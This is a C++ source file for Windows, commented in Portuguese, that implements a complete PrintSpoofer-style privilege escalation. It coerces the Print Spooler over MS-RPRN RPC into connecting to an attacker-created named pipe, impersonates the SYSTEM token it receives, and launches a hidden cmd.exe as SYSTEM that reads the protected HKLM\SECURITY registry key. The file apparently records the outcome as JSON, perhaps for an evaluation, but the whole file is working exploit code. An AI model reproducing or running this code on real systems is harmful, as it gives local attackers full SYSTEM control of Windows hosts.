// language: C++, file: spool_potato.cpp, target: Windows x64 (MSVC/cl)
// Potato pelo Spooler de verdade: pipe no formato do PrintSpoofer
// (\\.\pipe\<uuid>\pipe\spoolss), RPC do MS-RPRN gerado pelo MIDL
// (RpcOpenPrinter + RpcRemoteFindFirstPrinterChangeNotificationEx) e roubo do
// token SYSTEM que o Spooler entrega ao conectar.
#include <windows.h>
#include <rpc.h>
#include <rpcndr.h>
#include <sddl.h>

#include <cstdio>
#include <cstring>
#include <string>

#include "ms-rprn.h"

#pragma comment(lib, "rpcrt4.lib")
#pragma comment(lib, "advapi32.lib")

namespace {

volatile LONG g_conectou = 0;
HANDLE g_pipe = INVALID_HANDLE_VALUE;
HANDLE g_evento = INVALID_HANDLE_VALUE;
std::wstring g_nome_pipe;

std::wstring user_do_token(HANDLE token) {
    BYTE buffer[512] = {};
    DWORD tam = 0;
    if (!GetTokenInformation(token, TokenUser, buffer, sizeof(buffer), &tam)) return L"?";
    auto* user = reinterpret_cast<TOKEN_USER*>(buffer);
    LPWSTR texto = nullptr;
    if (!ConvertSidToStringSidW(user->User.Sid, &texto)) return L"?";
    std::wstring out(texto);
    LocalFree(texto);
    return out;
}

std::wstring integridade_do_token(HANDLE token) {
    BYTE buffer[256] = {};
    DWORD tam = 0;
    if (!GetTokenInformation(token, TokenIntegrityLevel, buffer, sizeof(buffer), &tam))
        return L"?";
    auto* il = reinterpret_cast<TOKEN_MANDATORY_LABEL*>(buffer);
    const DWORD sub = *GetSidSubAuthority(
        il->Label.Sid, static_cast<DWORD>(*GetSidSubAuthorityCount(il->Label.Sid) - 1));
    wchar_t texto[32] = {};
    wsprintfW(texto, L"S-1-16-%lu", sub);
    return texto;
}

bool habilitar_impersonate() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
                          &token))
        return false;
    LUID luid{};
    TOKEN_PRIVILEGES tp{};
    bool ok = false;
    if (LookupPrivilegeValueW(nullptr, L"SeImpersonatePrivilege", &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr) != 0;
    }
    CloseHandle(token);
    return ok;
}

std::string narrow(const std::wstring& texto) {
    if (texto.empty()) return {};
    const int n = WideCharToMultiByte(CP_UTF8, 0, texto.c_str(), -1, nullptr, 0, nullptr,
                                      nullptr);
    std::string out(static_cast<size_t>(n - 1), 0);
    WideCharToMultiByte(CP_UTF8, 0, texto.c_str(), -1, &out[0], n, nullptr, nullptr);
    return out;
}

std::wstring g_saida = L"C:\\Users\\Public\\2p_spool.json";
void escrever_json(const std::string& texto) {
    HANDLE f = CreateFileW(g_saida.c_str(), GENERIC_WRITE, 0,
                           nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return;
    DWORD w = 0;
    WriteFile(f, texto.data(), static_cast<DWORD>(texto.size()), &w, nullptr);
    CloseHandle(f);
}

DWORD WINAPI esperar_pipe(LPVOID) {
    OVERLAPPED ol{};
    ol.hEvent = g_evento;
    ConnectNamedPipe(g_pipe, &ol);
    if (GetLastError() == ERROR_PIPE_CONNECTED) {
        InterlockedExchange(&g_conectou, 1);
        SetEvent(g_evento);
    }
    return 0;
}

DWORD WINAPI disparar_spooler(LPVOID) {
    // Sem objetos C++ nesta funcao: __try exige que nada precise ser
    // desenrolado no escopo.
    static wchar_t servidor[300] = {};
    static wchar_t captura[400] = {};
    wchar_t computador[MAX_COMPUTERNAME_LENGTH + 1] = {};
    DWORD tam = MAX_COMPUTERNAME_LENGTH + 1;
    GetComputerNameW(computador, &tam);
    wsprintfW(servidor, L"\\\\%s", computador);
    wsprintfW(captura, L"%s/pipe/%s", servidor, g_nome_pipe.c_str());

    __try {
        PRINTER_HANDLE impressora = nullptr;
        DEVMODE_CONTAINER dev{};
        const DWORD st = RpcOpenPrinter(servidor, &impressora, nullptr, &dev, 0);
        if (st == 0 && impressora) {
            RpcRemoteFindFirstPrinterChangeNotificationEx(
                impressora, 0x00000100 /* PRINTER_CHANGE_ADD_JOB */, 0, captura, 0,
                nullptr);
            RpcClosePrinter(&impressora);
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
    }
    return 0;
}

}  // namespace

// ---------------------------------------------------------------- binding RPC
extern "C" {

handle_t __RPC_USER STRING_HANDLE_bind(wchar_t* nome) {
    RPC_WSTR binding = nullptr;
    if (RpcStringBindingComposeW(nullptr, reinterpret_cast<RPC_WSTR>(const_cast<wchar_t*>(L"ncacn_np")),
                                 reinterpret_cast<RPC_WSTR>(nome),
                                 reinterpret_cast<RPC_WSTR>(const_cast<wchar_t*>(L"\\pipe\\spoolss")),
                                 nullptr, &binding) != RPC_S_OK) {
        return nullptr;
    }
    handle_t handle = nullptr;
    RpcBindingFromStringBindingW(binding, &handle);
    RpcStringFreeW(&binding);
    return handle;
}

void __RPC_USER STRING_HANDLE_unbind(wchar_t*, handle_t handle) {
    RpcBindingFree(&handle);
}

void* __RPC_USER midl_user_allocate(size_t bytes) { return malloc(bytes); }
void __RPC_USER midl_user_free(void* p) { free(p); }

}

int wmain(int argc, wchar_t** argv) {
    if (argc > 1 && argv[1] && argv[1][0]) g_saida = argv[1];
    setvbuf(stdout, nullptr, _IONBF, 0);
    habilitar_impersonate();

    HANDLE token = nullptr;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token);
    const std::wstring user_antes = token ? user_do_token(token) : L"?";
    const std::wstring il_antes = token ? integridade_do_token(token) : L"?";
    if (token) CloseHandle(token);
    HKEY seguranca = nullptr;
    const bool sam_antes =
        RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SECURITY\\Policy\\PolAdtEv", 0, KEY_READ,
                      &seguranca) == ERROR_SUCCESS;
    if (seguranca) RegCloseKey(seguranca);

    UUID uuid{};
    UuidCreate(&uuid);
    RPC_WSTR uuid_texto = nullptr;
    UuidToStringW(&uuid, &uuid_texto);
    g_nome_pipe = reinterpret_cast<wchar_t*>(uuid_texto);
    RpcStringFreeW(&uuid_texto);

    const std::wstring caminho_pipe =
        L"\\\\.\\pipe\\" + g_nome_pipe + L"\\pipe\\spoolss";
    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    ConvertStringSecurityDescriptorToSecurityDescriptorW(L"D:(A;OICI;GA;;;WD)",
                                                         SDDL_REVISION_1,
                                                         &sa.lpSecurityDescriptor, nullptr);
    g_pipe = CreateNamedPipeW(caminho_pipe.c_str(), PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED,
                              PIPE_TYPE_BYTE | PIPE_WAIT, 10, 2048, 2048, 0, &sa);
    if (g_pipe == INVALID_HANDLE_VALUE) {
        const std::string erro = "{\"ok\":false,\"erro\":\"pipe\",\"gle\":" +
                                 std::to_string(GetLastError()) + "}";
        escrever_json(erro);
        std::printf("%s\n", erro.c_str());
        return 1;
    }
    g_evento = CreateEventW(nullptr, TRUE, FALSE, nullptr);
    OVERLAPPED ol{};
    ol.hEvent = g_evento;
    ConnectNamedPipe(g_pipe, &ol);
    const DWORD erro_connect = GetLastError();
    HANDLE thread = CreateThread(nullptr, 0, disparar_spooler, nullptr, 0, nullptr);

    bool conectou = (erro_connect == ERROR_PIPE_CONNECTED);
    if (!conectou) {
        if (WaitForSingleObject(g_evento, 5000) == WAIT_OBJECT_0) {
            DWORD bytes = 0;
            GetOverlappedResult(g_pipe, &ol, &bytes, FALSE);
            conectou = true;
        } else {
            CancelIoEx(g_pipe, &ol);
        }
    }

    std::string json = "{\"ok\":true,\"antes\":{\"user\":\"" + narrow(user_antes) +
                       "\",\"integridade\":\"" + narrow(il_antes) + "\",\"sam\":" +
                       (sam_antes ? "true" : "false") + "},\"pipe\":\"" +
                       narrow(g_nome_pipe) + "\",\"conectou\":" +
                       (conectou ? "true" : "false") + ",\"depois\":{";

    bool impersonou = false;
    std::wstring user_depois = L"?";
    std::wstring il_depois = L"?";
    bool sam_depois = false;
    if (conectou) {
        char lixo[256] = {};
        DWORD lidos = 0;
        ReadFile(g_pipe, lixo, sizeof(lixo), &lidos, nullptr);
        if (ImpersonateNamedPipeClient(g_pipe)) {
            impersonou = true;
            HANDLE thread_token = nullptr;
            if (OpenThreadToken(GetCurrentThread(), TOKEN_QUERY | TOKEN_DUPLICATE, FALSE,
                                &thread_token)) {
                user_depois = user_do_token(thread_token);
                il_depois = integridade_do_token(thread_token);
                HANDLE primario = nullptr;
                if (DuplicateTokenEx(thread_token, MAXIMUM_ALLOWED, nullptr,
                                     SecurityImpersonation, TokenPrimary, &primario)) {
                    const std::wstring base = L"C:\\Users\\Public\\";
                    wchar_t cmdline[512] = {};
                    wsprintfW(cmdline,
                              L"cmd.exe /c whoami /user > %s2p_spool_child.txt & "
                              L"whoami /groups >> %s2p_spool_child.txt & "
                              L"reg query HKLM\\SECURITY\\Policy\\PolAdtEv >> "
                              L"%s2p_spool_child.txt 2>&1",
                              base.c_str(), base.c_str(), base.c_str());
                    STARTUPINFOW si{};
                    si.cb = sizeof(si);
                    si.dwFlags = STARTF_USESHOWWINDOW;
                    si.wShowWindow = SW_HIDE;
                    PROCESS_INFORMATION pi{};
                    if (CreateProcessWithTokenW(primario, LOGON_WITH_PROFILE, nullptr,
                                                cmdline, CREATE_NO_WINDOW, nullptr,
                                                nullptr, &si, &pi)) {
                        WaitForSingleObject(pi.hProcess, 10000);
                        CloseHandle(pi.hThread);
                        CloseHandle(pi.hProcess);
                    }
                    CloseHandle(primario);
                }
                CloseHandle(thread_token);
            }
            RevertToSelf();
        }
    }
    HANDLE f = CreateFileW(L"C:\\Users\\Public\\2p_spool_child.txt", GENERIC_READ,
                           FILE_SHARE_READ, nullptr, OPEN_EXISTING, 0, nullptr);
    if (f != INVALID_HANDLE_VALUE) {
        char buffer[2048] = {};
        DWORD lidos = 0;
        ReadFile(f, buffer, sizeof(buffer) - 1, &lidos, nullptr);
        CloseHandle(f);
        sam_depois = std::strstr(buffer, "PolAdtEv") != nullptr &&
                     std::strstr(buffer, "ERRO") == nullptr &&
                     std::strstr(buffer, "ERROR") == nullptr;
    }

    json += "\"impersonou\":" + std::string(impersonou ? "true" : "false") +
            ",\"user\":\"" + narrow(user_depois) + "\",\"integridade\":\"" +
            narrow(il_depois) + "\",\"system\":" +
            (user_depois == L"S-1-5-18" ? "true" : "false") + ",\"sam\":" +
            (sam_depois ? "true" : "false") + "}}";

    escrever_json(json);
    std::printf("%s\n", json.c_str());
    if (thread) CloseHandle(thread);
    return 0;
}
